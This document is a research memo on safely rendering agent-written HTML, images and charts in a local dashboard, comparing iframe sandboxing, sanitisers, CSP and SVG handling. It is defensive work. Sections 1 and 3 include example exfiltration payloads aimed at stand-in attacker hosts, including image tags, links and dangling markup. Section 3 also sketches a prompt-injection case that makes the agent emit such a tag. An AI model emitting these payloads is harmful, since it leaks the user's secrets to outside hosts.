# Safely rendering agent-authored HTML (with images and charts) in desk

Research date: 2026-12-09. Every item under "Cited Findings" was read from the linked page in this session unless it's marked "(search summary only)", which means I saw it in a search-result summary and didn't open the page. Items under "Inferences" are my reasoning and aren't sourced. Items under "Gaps" were not researched or couldn't be confirmed.

## 1. Sandboxed iframes: what `sandbox`, `srcdoc` and separate origins give you; auto-sizing; costs

### Takeaway
A sandboxed iframe without `allow-same-origin` gives the content an opaque origin, so it can't reach desk's DOM, cookies or storage, and without `allow-scripts` it can't run script at all. It's the right tool when the content needs to run JavaScript (MCP Apps, Artifacts); for static status updates it costs you cross-frame text selection and script-free auto-sizing, which as of December 2026 only Chrome/Edge 154+ offer natively.

### Cited Findings
- `sandbox` with an empty value applies all restrictions; tokens lift individual ones. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- `allow-same-origin`: "If this token is not used, the resource is treated as being from a special origin that always fails the same-origin policy (potentially preventing access to data storage/cookies and some JavaScript APIs)." — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- `allow-scripts`: "Allows the page to run scripts (but not create pop-up windows). If this keyword is not used, this operation is not allowed." — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Combining both on same-origin content defeats the sandbox: "it is strongly discouraged to use both `allow-scripts` and `allow-same-origin`, as that lets the embedded document remove the `sandbox` attribute — making it no more secure than not using the `sandbox` attribute at all." — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- With `allow-same-origin` and no `allow-scripts`, the parent can still read and modify the iframe's DOM: "a same-origin parent document can still access and interact with the iframe's DOM even if `allow-scripts` is not set." — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Other tokens: `allow-forms` (without it, forms display but submitting does nothing), `allow-popups` (without it, `target="_blank"` and `window.open` silently fail), `allow-popups-to-escape-sandbox`, `allow-top-navigation`, `allow-top-navigation-by-user-activation`, `allow-downloads`, `allow-modals`. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- `srcdoc` is inline HTML that overrides `src`; the document's location is `about:srcdoc`, and relative URLs resolve against the embedding page's URL. — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- The iframe `csp` attribute sets "A Content Security Policy enforced for the embedded resource". — [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- A CSP `<meta>` tag inside a `sandbox="allow-scripts"` iframe can't be removed or replaced by the script running in it; Simon Willison tested Chromium and Firefox in April 2026 and found meta-tag policies are "enforced at parse time, and persist even when the iframe is navigated to a data: URI." — [Simon Willison, 3 Apr 2026](https://simonwillison.net/2026/Apr/3/test-csp-iframe-escape/)
- Auto-sizing without a postMessage script: Chrome 154 and Edge 154 added "responsive iframes". The parent sets `frame-sizing: content-height;` on the iframe and the embedded document opts in with `<meta name="responsive-embedded-sizing" content="allow-origins=*">` (the tag can't be added after load). Later size changes need the embedded document to call `window.requestResize()`. Firefox and Safari are listed as not supported. Blog post dated 16 September 2026. — [Chrome for Developers: Responsive iframes in Chrome 154](https://developer.chrome.com/blog/responsive-iframes)
- MDN labels `frame-sizing` as experimental (search summary only). — [MDN frame-sizing](https://developer.mozilla.org/en-US/docs/Web/CSS/Reference/Properties/frame-sizing)
- The established pattern, which responsive iframes are meant to replace, is that the embedded page measures itself, sends its size with `postMessage()`, and the parent sets the iframe height. — [Chrome for Developers: Responsive iframes in Chrome 154](https://developer.chrome.com/blog/responsive-iframes)
- MCP Apps uses exactly that script-based pattern: the view sends `ui/notifications/size-changed` and the host resizes the iframe. — [MCP Apps spec 2026-01-26](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)

### Inferences
- For desk there are three realistic iframe set-ups: (a) `sandbox=""` + `srcdoc` (no scripts, opaque origin) — safest, but the parent can't read the frame's DOM, so it can't measure height or read a text selection; (b) `sandbox="allow-same-origin"` + `srcdoc` (no scripts, but the parent can reach in) — the parent can measure `scrollHeight` and read the frame's `Selection`, and the content still can't run script, but the content's CSS and remote fetches are only limited by a CSP you place inside the frame; (c) `sandbox="allow-scripts"` on a separate origin — needed only if agent content must run JavaScript.
- Set-up (b) fixes sizing and selection access but leaves the cost that a `<details>` toggle changes the content height with no script inside to report it; the parent would need a `ResizeObserver`/`toggle` listener attached from outside to the frame's document.
- A selection can't span two frames, and the highlight-and-comment feature would need per-frame selection listeners and coordinate translation for the comment pop-up. That's a real cost for a feature that is central to desk.
- An iframe doesn't inherit the dashboard's stylesheet, so theme, fonts and dark mode have to be injected into every `srcdoc`.
- An iframe by itself doesn't stop exfiltration: an `<img src="https://attacker/?data">` inside the frame still fires unless the frame has its own CSP. So iframes don't remove the need for the CSP and image rules in sections 3 and 5.

### Gaps
- I didn't find a measured source for the performance cost of many iframes (for example 50-200 status updates on one page). Each iframe is a separate document with its own style and layout work; I can't put a number on it.
- The Chrome blog doesn't say whether `frame-sizing: content-height` works for a `srcdoc` iframe sandboxed without `allow-scripts`. This needs a direct test.
- I didn't read the WHATWG HTML spec text for sandbox flags directly; the MDN page was used instead.

## 2. Sanitisation: DOMPurify, the Sanitizer API, server-side sanitisers, and a fitting allow-list

### Takeaway
DOMPurify (3.5.1, released 2 December per its releases page) is still the practical choice in December 2026: it's actively patched, configurable with an explicit allow-list plus hooks, and works in every browser. `Element.setHTML()` has shipped in Firefox 148 (February 2026) and is reported for Chrome/Edge 146 but not Safari, and its default configuration drops `img`, `class`, `style` and `details`, so desk would need a custom config and a fallback anyway.

### Cited Findings
**DOMPurify**
- Latest releases as listed on the releases page: 3.5.1 (02 Dec), 3.5.0 (22 Nov), 3.4.18 (14 Nov), 3.4.17 (12 Oct). The page omits years in headers; Snyk dates 3.4.17 to 12 Oct 2026 (search summary only), so these are 2026 dates. The README also states v3.5.1. — [DOMPurify releases](https://github.com/cure53/DOMPurify/releases); [DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md); [Snyk dompurify](https://security.snyk.io/package/npm/dompurify)
- 2026 had a steady stream of fixes in the 3.4.x line, mostly around `IN_PLACE`, `SAFE_FOR_TEMPLATES`, hooks and DOM clobbering; 3.4.14 (19 Aug) "Fixed possible bypasses when risky tags are allow-listed". — [DOMPurify releases](https://github.com/cure53/DOMPurify/releases)
- A HIGH-rated XSS, CVE-2026-47423, affected 3.4.4-3.4.5 according to an OX Security advisory list (search summary only; not checked against the CVE record). — [OX Security dompurify](https://www.ox.security/ox-radar/npm/dompurify/)
- Config: `ALLOWED_TAGS` / `ALLOWED_ATTR` set the allow-lists; `FORBID_TAGS` / `FORBID_ATTR` add to the block-list (the README's examples forbid `style` tags and `style` attributes); `ADD_TAGS` extends the defaults; `USE_PROFILES` accepts `html`, `svg`, `svgFilters`, `mathMl` and overrides `ALLOWED_TAGS`/`ALLOWED_ATTR`; `ALLOW_DATA_ATTR` and `ALLOW_ARIA_ATTR` default to true; `ALLOWED_URI_REGEXP` sets permitted URI schemes; `ADD_DATA_URI_TAGS` extends which elements may use `data:` URIs; `SANITIZE_DOM` (default true) is the DOM-clobbering protection; `SANITIZE_NAMED_PROPS` (default false) prefixes `id`/`name` values with `user-content-`; `RETURN_DOM_FRAGMENT` returns a DocumentFragment; `RETURN_TRUSTED_TYPE` returns TrustedHTML. — [DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md)
- Hooks: `beforeSanitizeElements`, `uponSanitizeElement`, `afterSanitizeElements`, `beforeSanitizeAttributes`, `uponSanitizeAttribute`, `afterSanitizeAttributes`, `beforeSanitizeShadowDOM`, `uponSanitizeShadowNode`, `afterSanitizeShadowDOM`. — [DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md)
- By default DOMPurify allows CSS (`style` attributes). — [DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md)
- Limits the README states: modifying sanitised HTML afterwards, or passing it through another library that alters it, can void the sanitisation; server-side use needs an up-to-date jsdom (v19 had bugs fixed in v20); happy-dom "is not safe" with DOMPurify; `DOMPurify.removed` is for debugging only. — [DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md)

**Browser Sanitizer API (`Element.setHTML`)**
- `setHTML()` parses, sanitises and inserts HTML; MDN calls it "an XSS-safe method" and marks it "Limited availability ... not Baseline because it does not work in some of the most widely-used browsers." — [MDN Element.setHTML](https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTML)
- Firefox 148 shipped it in February 2026; Mozilla described Firefox as "the first browser to ship this standardized security enhancing API". — [Mozilla Hacks, Feb 2026](https://hacks.mozilla.org/2026/02/goodbye-innerhtml-hello-sethtml-stronger-xss-protection-in-firefox-148/) (search summary only)
- web.dev lists support as Chrome 146, Edge 146, Firefox 148, Safari not supported. — [web.dev: Safe DOM manipulation with the Sanitizer API](https://web.dev/articles/sanitizer); contradicted by the [Web Platform Features Explorer](https://web-platform-dx.github.io/web-features-explorer/features/sanitizer/), which (search summary only) lists Chrome as not supported and points to a Chromium issue. I couldn't resolve this; the explorer entry may be stale.
- Chrome shipped an earlier, different Sanitizer API in Chrome 105 and deprecated it in Chrome 119 because the API shape changed (search summary only). — [Chrome: Sanitizer API deprecation](https://developer.chrome.com/blog/sanitizer-api-deprecation)
- The default configuration is much narrower than DOMPurify's default. As summarised from MDN: table elements and `summary` are allowed; `details`, `img`, `<style>`, `src`, `class`, `id`, `style`, `data-*` attributes and comments are removed; `href` is kept only on `<a>`. For SVG it allows `svg`, `g`, `path`, `rect`, `circle`, `ellipse`, `line`, `polygon`, `polyline`, `text`, `tspan`, `title`, `desc`, `defs`, `marker`, `a`, `foreignObject` and removes `image`, `use`, `style`, `script`, filters, `clipPath`, `mask`, `pattern`, gradients and `animate*`. `Sanitizer.removeUnsafe()` or an empty custom sanitizer removes only the XSS-unsafe items, which would keep `details`, `img`, `class`, `id`. — [MDN: Default sanitizer configuration](https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API/Default_sanitizer_configuration). Caveat: this came through a summarising fetch; the "`details` removed but `summary` allowed" detail is odd enough that it should be checked on the live page before relying on it.
- The baseline can't be overridden: a custom config that allows `script` still won't keep it. — [web.dev](https://web.dev/articles/sanitizer); [MDN Element.setHTML](https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTML)
- web.dev says DOMPurify "can serve as a fallback when the Sanitizer API is not implemented in the browser", and notes DOMPurify's string output gets parsed a second time on insertion, which costs time and is where mutation XSS can arise. — [web.dev](https://web.dev/articles/sanitizer)
- The web.dev article documents config keys `allowElements`, `blockElements`, `dropElements`, `allowAttributes`, `dropAttributes`; these look like the older draft's names and may not match the shipped API. — [web.dev](https://web.dev/articles/sanitizer)

**Server-side sanitisers**
- Bleach has been deprecated since January 2023 (mozilla/bleach issue #698), per its PyPI page (search summary only). — [bleach on PyPI](https://pypi.org/project/bleach/6.2.0)
- nh3 is the Python binding to the Rust ammonia library; `nh3.clean()` is the entry point and `nh3.ALLOWED_TAGS` is the adjustable default set (search summary only). — [nh3 docs](https://github.com/messense/nh3/blob/main/docs/index.rst)
- nh3's defaults allow "75 different tags" of general content (search summary only). — [Adam Johnson: Django: Sanitize incoming HTML fragments with nh3](https://adamj.eu/tech/2023/12/13/django-sanitize-incoming-html-nh3/)
- Behaviour difference: nh3/ammonia remove a disallowed tag (keeping its children) where bleach escaped it as text (search summary only). — [Bodhi issue 5509](https://www.github.com/fedora-infra/bodhi/issues/5509)

**A reference allow-list that already fits this use case (html-pipeline)**
- Elements: `h1`-`h6`, `br`, `b`, `i`, `strong`, `em`, `a`, `pre`, `code`, `img`, `tt`, `div`, `ins`, `del`, `sup`, `sub`, `p`, `picture`, `ol`, `ul`, `table`, `thead`, `tbody`, `tfoot`, `blockquote`, `dl`, `dt`, `dd`, `kbd`, `q`, `samp`, `var`, `hr`, `ruby`, `rt`, `rp`, `li`, `tr`, `td`, `th`, `s`, `strike`, `summary`, `details`, `caption`, `figure`, `figcaption`, `abbr`, `bdo`, `cite`, `dfn`, `mark`, `small`, `source`, `span`, `time`, `wbr`. — [html-pipeline sanitization_filter.rb](https://github.com/gjtorikian/html-pipeline/blob/main/lib/html_pipeline/sanitization_filter.rb)
- Attributes: `a[href]`, `img[src, longdesc, loading, alt]`, plus a global list that includes `align`, `colspan`, `rowspan`, `headers`, `scope`, `open`, `width`, `height`, `title`, `lang`, `dir`, `role`, `aria-label`, `aria-labelledby`, `aria-describedby`, `aria-hidden`, `id`, `name`, `start`, `type`, `value`, `datetime`. Neither `style` nor `class` is in the list. `img src` protocols are limited to `http`, `https` and relative. No SVG elements are allowed. — [html-pipeline sanitization_filter.rb](https://github.com/gjtorikian/html-pipeline/blob/main/lib/html_pipeline/sanitization_filter.rb)

### Inferences
- The html-pipeline list (minus form-related global attributes such as `action`, `method`, `name`, `accept`, `enctype`, which are pointless without `form` and risk DOM clobbering via `id`/`name`) is a good starting allow-list for desk; it already has `details`/`summary`, tables, code and `img`, and it shows that a widely used renderer gets by without `style` or `class`.
- Sanitising in the browser with DOMPurify means the sanitiser uses the same HTML parser that will render the result, which avoids parser-difference bugs between a server-side parser and the browser. A server-side pass (nh3 if desk's backend is Python) is then optional defence in depth, not the primary control.
- Use `RETURN_DOM_FRAGMENT: true` and append the fragment, not a string assigned to `innerHTML`; that avoids the second parse web.dev mentions.
- A reasonable migration path: keep DOMPurify now; later, feature-detect `setHTML` and pass it a custom `Sanitizer` built from the same allow-list. Because desk is single-user, the user's own browser is the only one that matters, which makes adopting `setHTML` easier than for a public site.
- With `ALLOW_DATA_ATTR` true by default, desk should set it false (or reserve a prefix), so agent HTML can't set `data-*` attributes that desk's own frontend code reads.

### Gaps
- Go bluemonday and Rust ammonia (beyond what nh3's docs imply) weren't researched this session; no current version or status confirmed.
- I didn't confirm the exact Chrome stable milestone for the current `setHTML()` on chromestatus; web.dev's "Chrome 146" is the only first-party figure and one tracker contradicts it.
- Safari's plans for the Sanitizer API weren't found.
- The html-pipeline file read is from `gjtorikian/html-pipeline` (the maintained open-source library). I didn't confirm it's identical to what github.com runs in production, and `github/markup`'s README wasn't opened.

## 3. Content Security Policy for the dashboard, CSS exfiltration and dangling markup

### Takeaway
The CSP is the second layer that still holds if the sanitiser is bypassed: with `script-src 'self'` injected script doesn't run, and with `img-src 'self'` plus `connect-src 'self'` an injected element has no remote URL to send data to. Allowing `style` attributes and remote images are the two choices that most widen the exfiltration surface, so desk should allow neither.

### Cited Findings
- OWASP's tighter baseline policy: `Content-Security-Policy: default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; frame-ancestors 'self'; form-action 'self';` — [OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- OWASP strict-CSP examples add `object-src 'none'; base-uri 'none';`. — [OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- `base-uri` restricts what `<base>` can set (a document directive); `form-action` restricts where forms can submit (a navigation directive); `frame-ancestors` doesn't fall back to `default-src` and is ignored in a `<meta>` tag. Fetch directives fall back to `default-src`. — [OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- `connect-src` governs fetch, XHR, EventSource, beacon and WebSocket connections. — [OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- Dangling markup: an unclosed `<img src='https://attacker/?` makes the browser send the page text up to the next quote to the attacker. PortSwigger notes a policy that stops `img` from loading external resources prevents some, but not all, of these attacks, and that Chrome blocks URLs containing raw angle brackets and newlines (search summary only). — [PortSwigger: Dangling markup injection](https://portswigger.net/web-security/cross-site-scripting/dangling-markup)
- CSS exfiltration with attribute selectors (for example `input[value^=a] { background: url(...) }`) needs a stylesheet context; inside a `style` attribute no selectors are available, so the attacker can only style the element they're in (search summary only). — [Jorian Woltjer: CSS injection](https://book.jorianwoltjer.com/web/client-side/css-injection)
- If `img-src` blocks external images, other fetch types such as fonts can still be used as the channel unless `font-src`/`connect-src`/`default-src` block them too (search summary only). — [Jorian Woltjer: CSS injection](https://book.jorianwoltjer.com/web/client-side/css-injection)
- PortSwigger's "Blind CSS exfiltration" research shows whole-page data extraction from a stylesheet injection (search summary only; page not opened). — [PortSwigger: Blind CSS Exfiltration](https://portswigger.net/research/blind-css-exfiltration)
- A 2025 technique called "Inline Style Exfiltration" reportedly leaks attribute values using only inline styles; the suggested hardening is `style-src-attr 'none'` with restricted `img-src`/`connect-src` and `base-uri 'none'` (search summary only, from a secondary blog post; unverified). — [dev.to: inline style exfiltration](https://dev.to/kreshby/how-reactnextjs-developers-can-defend-against-inline-style-exfiltration-ise-1hlo)
- A Sitepoint article describes CVE-2026-2441 as a Chrome CSS-exfiltration zero-day chaining `@import` with attribute selectors (search summary only; not verified against the CVE record). — [Sitepoint](https://www.sitepoint.com/zero-day-css-cve-2026-2441-security-vulnerability/)
- GitHub's allow-list (html-pipeline) permits neither the `style` attribute nor `<style>`. — [html-pipeline sanitization_filter.rb](https://github.com/gjtorikian/html-pipeline/blob/main/lib/html_pipeline/sanitization_filter.rb)

### Inferences
- The exfiltration path that matters for desk: an injected instruction makes the agent emit `<img src="https://attacker.example/?q=<secret the agent saw>">`. No script is needed, and the request fires when the user opens the dashboard. `img-src 'self'` (no `https:`, no `data:` needed if attachments are served by the backend) closes it at the browser level, and the sanitiser rule "`img src` must match the attachment URL pattern" closes it at the content level.
- Even with a `style` attribute limited to the element it's on, `background-image: url(https://attacker/...)` is a fetch. `img-src 'self'` blocks that too (background images are governed by `img-src`), but dropping `style` entirely is simpler and also stops overlay tricks (`position: fixed` content that covers desk's own UI to imitate it).
- Links remain an exfiltration and phishing channel that CSP doesn't cover: `<a href="https://attacker/?data">click to view the report</a>` works if the user clicks. Mitigations: restrict `href` to `http`/`https`/`mailto`, add `rel="noopener noreferrer"` and `target="_blank"` in a sanitiser hook, and show the destination host next to or on hover of every external link.
- Because desk is a local app, also bind the backend to `127.0.0.1`, check the `Host`/`Origin` header, and set `frame-ancestors 'none'`, so other web pages can't embed or call it. CSP protects the page; it doesn't protect an unauthenticated localhost API from other origins.
- Send the CSP as an HTTP header, not a `<meta>` tag, because `frame-ancestors` is ignored in meta.

### Gaps
- MDN's CSP directive pages weren't opened this session, so the statements "inline `style` attributes are blocked when `style-src` lacks `'unsafe-inline'`" and "CSS `url()` images are governed by `img-src`" are from my prior knowledge, not a page read today. They should be confirmed against MDN `style-src`/`style-src-attr`/`img-src`.
- I didn't verify the Inline Style Exfiltration technique against a primary source.

## 4. How comparable products render untrusted rich content

### Takeaway
Products split into two groups: those that show static rich text sanitise to an allow-list with no `style` and proxy or restrict images (GitHub, Jupyter for untrusted output); those that let content run script put it in a sandboxed iframe on a different origin with a restrictive default CSP (MCP Apps, Claude Artifacts). desk's status updates belong to the first group.

### Cited Findings
**GitHub**
- The html-pipeline sanitisation allow-list includes `details` and `summary`, tables, `img`, `picture`, `kbd`, `ins`/`del`, `sup`/`sub`; no `style`, `class`, `script`, `iframe`, `svg` or form controls; `img src` limited to http, https and relative URLs. — [html-pipeline sanitization_filter.rb](https://github.com/gjtorikian/html-pipeline/blob/main/lib/html_pipeline/sanitization_filter.rb)
- GitHub proxies images through Camo, which gives each image an anonymised URL starting `https://<subdomain>.githubusercontent.com/`; the stated purpose is that the proxy "hides your browser details and related information from other users." — [GitHub Docs: About anonymized URLs](https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/about-anonymized-urls)
- GFM has a "Disallowed Raw HTML (extension)" section (6.11) that filters a set of tags. — [GFM spec](https://github.github.com/gfm/#disallowed-raw-html-extension-) (table of contents seen; section body not retrieved)
- GitHub Actions job summaries accept GitHub-flavoured Markdown written to `$GITHUB_STEP_SUMMARY`, announced May 2022; third-party toolkit docs describe the content as GFM with embedded HTML that's sanitised before rendering, with a 1 MiB per-step limit (search summary only; the secondary sources disagree on how much raw HTML survives). — [GitHub Blog: Supercharging GitHub Actions with Job Summaries](https://github.blog/news-insights/product-news/supercharging-github-actions-with-job-summaries/)

**Jupyter**
- Trust is decided by "Did the current user do this?": output the current user produced by running code is trusted; output from others, and HTML/JavaScript in Markdown cells, is never trusted. — [Jupyter Server security docs](https://jupyter-server.readthedocs.io/en/latest/operators/security.html)
- "Untrusted HTML is sanitized, and untrusted JavaScript is never executed"; in Markdown cells "all Javascript (including click event handlers, etc.) and CSS will be stripped." — [Jupyter Server security docs](https://jupyter-server.readthedocs.io/en/latest/operators/security.html)
- Trust is recorded as a signature (digest of the notebook plus a secret key) in a per-user database; on open, "If a match is found, HTML and Javascript output in the notebook will be trusted at load." `jupyter trust` or File / Trust Notebook trusts explicitly. — [Jupyter Server security docs](https://jupyter-server.readthedocs.io/en/latest/operators/security.html)

**MCP Apps (and MCP-UI)**
- MCP Apps render server-supplied HTML (`ui://` resources, MIME type `text/html;profile=mcp-app`) in "a sandboxed iframe controlled by the host"; "They can't access the parent page, steal cookies, or escape their container." All communication is JSON-RPC over `postMessage`. — [MCP Apps docs](https://modelcontextprotocol.io/docs/extensions/apps); [MCP Apps spec 2026-01-26](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)
- The spec requires, for web hosts, an intermediate sandbox proxy on a different origin: "If the Host is a web page, it MUST wrap the View and communicate with it through an intermediate Sandbox proxy." "The Host and the Sandbox MUST have different origins." The sandbox has `allow-scripts` and `allow-same-origin`. — [MCP Apps spec 2026-01-26](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)
- Default CSP when the resource declares none: `default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; media-src 'self' data:; connect-src 'none';`. Extra origins must be declared in `_meta.ui.csp` (`connectDomains`, `resourceDomains`, `frameDomains`, `baseUriDomains`). — [MCP Apps spec 2026-01-26](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)
- Supported hosts listed: Claude, Claude Desktop, VS Code GitHub Copilot, Microsoft 365 Copilot, Goose, Postman, MCPJam, Archestra.AI. `@mcp-ui/client` provides React components for hosts. — [MCP Apps docs](https://modelcontextprotocol.io/docs/extensions/apps)

**Claude Artifacts** (secondary sources only)
- Each published web artifact is reported to be served from its own origin, `<uuid>.frame.claudeusercontent.com`, not from claude.ai, so two artifacts can't read each other (search summary only). — [Pluto Security: Inside Claude Artifacts](https://pluto.security/blog/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- The CSP is reported to be delivered as an HTTP header rather than a meta tag, and the iframe omits `allow-same-origin` (search summary only). — [agentpatterns.ai: Browser sandbox for agent-generated HTML](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/)

### Inferences
- The MCP Apps default CSP is a useful reference for "what a careful host allows agent HTML to load by default": nothing remote, images only from self or `data:`, no network connections.
- Jupyter's model maps onto desk in one respect: desk could mark content by provenance. But in desk every update comes from an agent that may have read hostile text, so there's no "trusted" class of update; everything should take the untrusted path.
- Camo's main job for GitHub is hiding the viewer from the image host. For desk, a proxy doesn't solve exfiltration, because the secret is in the URL that the proxy would fetch. Refusing remote image URLs is what solves it.

### Gaps
- Slack, Discord and email clients weren't researched this session; no sourced claims about them. (From prior knowledge only: Slack and Discord don't accept HTML from integrations and use mrkdwn/Block Kit or Markdown/embeds; mail clients strip script and commonly block or proxy remote images. Unverified here.)
- No first-party Anthropic document describing the Artifacts sandbox was found; the two sources above are third-party write-ups.
- The body of GFM section 6.11 and GitHub's official job-summary documentation weren't retrieved, so the exact list of filtered tags and GitHub's own statement on summary sanitisation are missing.

## 5. Images and charts: attachments, `data:` URIs, inline SVG, server-rendered charts, declarative specs

### Takeaway
Attachments uploaded to the backend and referenced by id are the option that lets `img-src` stay at `'self'`, which is what blocks image-URL exfiltration. SVG shown through `<img>` can't run script; inline SVG can, so inline SVG needs its own narrow allow-list with `foreignObject`, `use`, `image`, `script`, `style` and the `animate` family removed.

### Cited Findings
- SVG referenced from an HTML `<img>` must have scripting disabled, whereas inline SVG runs in the host document's mode, so sanitisation is the only defence for inline SVG (search summary only; attributed to the SVG integration spec). — [W3C SVG integration draft](https://dvcs.w3.org/hg/svg2/specs/integration); [Grida: untrusted SVG rendering](https://grida.co/docs/wg/research/untrusted-svg-rendering)
- `foreignObject` embeds arbitrary HTML inside SVG, which reopens the whole HTML XSS surface; sanitisers must switch to HTML mode or strip at that boundary (search summary only). — [Grida: untrusted SVG rendering](https://grida.co/docs/wg/research/untrusted-svg-rendering)
- PortSwigger's "Scalable Vector Grief" reports a sanitiser that searched for lowercase `foreignobject` and missed the camel-cased element, and one that let `animate` through, which allowed animating a link's `href` into a `javascript:` URL (search summary only). — [PortSwigger: Scalable Vector Grief](https://portswigger.net/research/scalable-vector-grief)
- Firefox CVE-2022-28284: script injection from SVG files loaded via `use` and `animate`. A separate Mozilla bug found the Sanitizer API's fragment-only check on `use href` could be bypassed with `xlink:href` (search summary only). — [Mozilla bug 1754522](https://bugzilla.mozilla.org/show_bug.cgi?id=1754522); [Mozilla bug 1770888](https://bugzilla.mozilla.org/show_bug.cgi?id=1770888)
- The browser Sanitizer API's default config reflects the same judgement for SVG: it keeps basic shapes, `text`, `g`, `defs`, `marker`, `title` and removes `image`, `use`, `style`, `script`, filters, `mask`, `pattern`, gradients and `animate*`; presentation attributes such as `fill`, `stroke`, `transform`, `opacity` are allowed globally. It does keep `foreignObject`. — [MDN: Default sanitizer configuration](https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API/Default_sanitizer_configuration)
- DOMPurify has `svg` and `svgFilters` profiles in `USE_PROFILES`, and `ADD_DATA_URI_TAGS` controls which elements may carry `data:` URIs. — [DOMPurify README](https://github.com/cure53/DOMPurify/blob/main/README.md)
- MCP Apps' default CSP permits `img-src 'self' data:` — `data:` images are treated as acceptable by default there because they can't make a network request. — [MCP Apps spec 2026-01-26](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)
- Mermaid's `securityLevel`: `strict` (default) encodes tags in diagram text and disables click; `antiscript` allows HTML but removes script; `loose` allows HTML and click; `sandbox` renders in a sandboxed iframe so no JavaScript runs in that context. — [Mermaid usage docs](https://mermaid.js.org/config/usage.html)
- GitHub job summaries render Mermaid diagrams from Markdown (search summary only). — [atmarkit report on job summaries](https://atmarkit.itmedia.co.jp/ait/spv/2205/12/news058.html)

### Inferences
Trade-offs of each option, for desk:
- **Attachment by id** (agent uploads a PNG/JPEG/WebP/SVG to the backend, gets an id, writes `<img src="/attachments/<id>">`): keeps `img-src 'self'`; screenshots can be large without bloating the status HTML; the backend can validate the content type, cap size, and re-serve with `X-Content-Type-Options: nosniff`. Costs: an extra API call for the agent, and attachment lifetime has to be managed when an update is replaced.
- **`data:` URIs**: one self-contained payload and no upload step; can't cause a network request. Costs: base64 inflates size by about a third, the status HTML becomes large (bad for diffing, storage and the agent's own context if it re-reads it), and CSP needs `img-src data:`. A middle path: accept `data:` images at ingest and have the backend convert them to attachments before storing.
- **Inline SVG**: text in the chart is selectable and commentable, it can use `currentColor` so it follows the theme, and it's small for sparklines. Costs: the largest sanitiser surface of any option. If allowed, use an explicit list (`svg`, `g`, `path`, `rect`, `circle`, `ellipse`, `line`, `polyline`, `polygon`, `text`, `tspan`, `title`, `desc`, `defs`, `marker`, `linearGradient`, `stop`, `clipPath` at most) and no `href`/`xlink:href` on any SVG element, no `foreignObject`, `use`, `image`, `a`, `script`, `style`, `animate*`, `set`.
- **SVG as an attachment shown via `<img>`**: scripting disabled by the browser, so much less depends on the sanitiser. Costs: text isn't selectable, no theme inheritance. Never let the user open an attachment SVG as a top-level document from desk's origin without `Content-Security-Policy: sandbox` or `Content-Disposition: attachment` on that response, because there it would run script as desk's origin.
- **Server-side chart rendering to PNG/SVG** (the agent runs matplotlib or similar and uploads the result): this is just the attachment path; it needs nothing new in desk and is the lowest-risk way to get complex charts.
- **Declarative spec rendered by the frontend** (Vega-Lite JSON, Mermaid text in a fenced block): the agent sends data, not markup, so there's no HTML surface in the chart itself, and desk controls the styling. Costs: a large rendering dependency in the frontend, the library's own security posture becomes desk's (Mermaid must stay on `securityLevel: 'strict'`), and each library adds a spec language the agent can get wrong.

### Gaps
- Vega-Lite's security model (expression interpreter, CSP-compatible mode, remote data loading via `url`) wasn't researched this session; no sourced claims. It needs checking before adoption, in particular that specs can't make the frontend fetch remote data URLs.
- The SVG-integration claim about `<img>` disabling script comes via search summaries; the spec page itself wasn't opened.

## 6. Alternative to raw HTML: a constrained component vocabulary

### Takeaway
A constrained vocabulary (Markdown plus a few custom blocks, or a JSON block schema) removes the sanitiser from the trust path because the frontend generates all markup itself, but it costs expressiveness and agent familiarity. A small sanitised HTML subset with no `style`/`class` sits close to it in risk, as GitHub's renderer shows, while keeping `<details>`, tables and inline charts available without inventing syntax.

### Cited Findings
- GitHub's pipeline is the hybrid form: Markdown, plus raw HTML limited to an allow-list of about 60 elements with no `style` or `class`. — [html-pipeline sanitization_filter.rb](https://github.com/gjtorikian/html-pipeline/blob/main/lib/html_pipeline/sanitization_filter.rb)
- Jupyter treats Markdown-cell HTML as untrusted and sanitises it, stripping all JavaScript and CSS. — [Jupyter Server security docs](https://jupyter-server.readthedocs.io/en/latest/operators/security.html)
- DOMPurify needed repeated fixes through 2026, including "possible bypasses when risky tags are allow-listed" (3.4.14). — [DOMPurify releases](https://github.com/cure53/DOMPurify/releases)
